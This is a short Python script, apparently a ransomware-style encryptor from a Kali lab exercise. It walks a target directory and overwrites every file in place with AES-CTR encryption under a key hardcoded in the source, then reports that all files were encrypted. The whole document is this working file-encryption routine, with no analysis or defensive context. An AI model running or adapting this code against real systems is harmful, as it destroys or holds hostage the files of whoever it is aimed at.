from Crypto import Random
from Crypto.Cipher import AES
from Crypto.Util import Counter
import os
import os.path


key = b'\xff)b\xd3Z\x90i6\x13h\xf8\x8c\x06\x06)\x05'

def enc(fullpath, key):
   
    counter = Counter.new(128)
    
   
    c = AES.new(key, AES.MODE_CTR, counter=counter)

    
    with open(fullpath, 'r+b') as f:
        plaintext = f.read(16)
        while plaintext:
           
            f.seek(-len(plaintext), 1)
            
           
            f.write(c.encrypt(plaintext))
            
           
            plaintext = f.read(16)



target_directory = "/home/kali/Desktop/test"


for dirpath, subdir, files in os.walk(target_directory):
    for file in files:
        fullpath = os.path.join(dirpath, file)
        enc(fullpath, key)

print("Done, All files in target directory have been encrypted.")